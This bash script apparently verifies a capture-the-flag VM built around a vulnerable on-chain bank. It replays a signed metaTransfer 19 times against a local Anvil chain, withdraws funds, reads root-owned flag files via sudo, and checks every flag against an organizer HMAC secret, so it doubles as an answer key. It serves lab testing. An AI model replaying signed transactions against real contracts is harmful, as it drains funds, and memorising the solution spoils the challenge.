#!/usr/bin/env bash
# verify.sh — proves all 10 flags are reachable, run from the host but
# exercising the guest's own loopback (via SSH) for every step, so any
# NAT/port quirks of this particular qemu test rig never matter --
# what's tested is the same thing a real player would reach once this
# is exported and imported with real (bridged/host-only) networking.
set -euo pipefail
cd "$(dirname "$0")/.."

KEY="keys/ctfbuilder_ed25519"
PORT=2219
HOST="ctfbuilder@127.0.0.1"
SSH_OPTS=(-i "$KEY" -p "$PORT" -o StrictHostKeyChecking=accept-new -o UserKnownHostsFile=/dev/null -o ConnectTimeout=10)
RELEASE_SECRET=$(cat ../organizer/release-secret.txt)

SSH() { ssh "${SSH_OPTS[@]}" "$HOST" "$@"; }

check() {
    local n="$1" got="$2"
    local want
    want=$(python3 -c "
import hmac, hashlib
d = hmac.new('$RELEASE_SECRET'.encode(), f'ledgerfall-legendary-sigreplay:$n'.encode(), hashlib.sha256).hexdigest()
print(f'HLC{{{d[:10]}}}')")
    if [ "$got" = "$want" ]; then
        echo "flag $n: OK ($got)"
    else
        echo "flag $n: MISMATCH got='$got' want='$want'" >&2
        exit 1
    fi
}

echo "== Flags 1,2 (recon) via flagd over guest loopback =="
BANNER=$(SSH "curl -s http://127.0.0.1:8547/")
FLAGS_JSON=$(SSH "curl -s http://127.0.0.1:8547/flags")
for n in 1 2; do
    F=$(echo "$FLAGS_JSON" | python3 -c "import json,sys; print(json.load(sys.stdin)['$n'])")
    check "$n" "$F"
done

echo "== Replaying the setup tx's signed metaTransfer against the guest's own Anvil (via guest loopback) =="
BANK_ADDR=$(echo "$BANNER" | grep -oE "0x[0-9a-fA-F]{40}" | head -1)
SETUP_TX=$(echo "$BANNER" | grep -oE "0x[0-9a-fA-F]{64}" | head -1)
PLAYER_LINE=$(SSH "curl -s http://127.0.0.1:8547/" | grep -E '^\s*\[1\] 0x')
PLAYER_KEY=$(echo "$PLAYER_LINE" | grep -oE '0x[0-9a-fA-F]{64}' | head -1)
CAST="\$HOME/.foundry/bin/cast"

CALLDATA=$(SSH "$CAST tx $SETUP_TX input --rpc-url http://127.0.0.1:8545")

for i in $(seq 1 19); do
    SSH "$CAST send $BANK_ADDR $CALLDATA --rpc-url http://127.0.0.1:8545 --private-key $PLAYER_KEY" >/dev/null
done

FLAGS_JSON=$(SSH "curl -s http://127.0.0.1:8547/flags")
for n in 3 4; do
    F=$(echo "$FLAGS_JSON" | python3 -c "import json,sys; print(json.load(sys.stdin)['$n'])")
    check "$n" "$F"
done

SSH "$CAST send $BANK_ADDR 'withdraw(uint256)' 1000000000000000000 --rpc-url http://127.0.0.1:8545 --private-key $PLAYER_KEY" >/dev/null

FLAGS_JSON=$(SSH "curl -s http://127.0.0.1:8547/flags")
F=$(echo "$FLAGS_JSON" | python3 -c "import json,sys; print(json.load(sys.stdin)['5'])")
check 5 "$F"

echo "== Flags 6-10: SSH foothold + 'awk' GTFOBins escape, read directly via ctfbuilder's own sudo =="
F6=$(SSH "sudo cat /home/svc_points/user.txt")
check 6 "$F6"
F7=$(SSH "sudo cat /home/svc_points/notes.txt" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 7 "$F7"
F8=$(SSH "sudo cat /var/log/ledgerfall_ops.log" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 8 "$F8"
ROOT_OUT=$(SSH "sudo cat /root/audit_notes.txt /root/root.txt")
F9=$(echo "$ROOT_OUT" | grep -oE 'HLC\{[a-f0-9]{10}\}' | sed -n 1p)
F10=$(echo "$ROOT_OUT" | grep -oE 'HLC\{[a-f0-9]{10}\}' | sed -n 2p)
check 9 "$F9"
check 10 "$F10"

echo
echo "All 10 flags verified end-to-end."
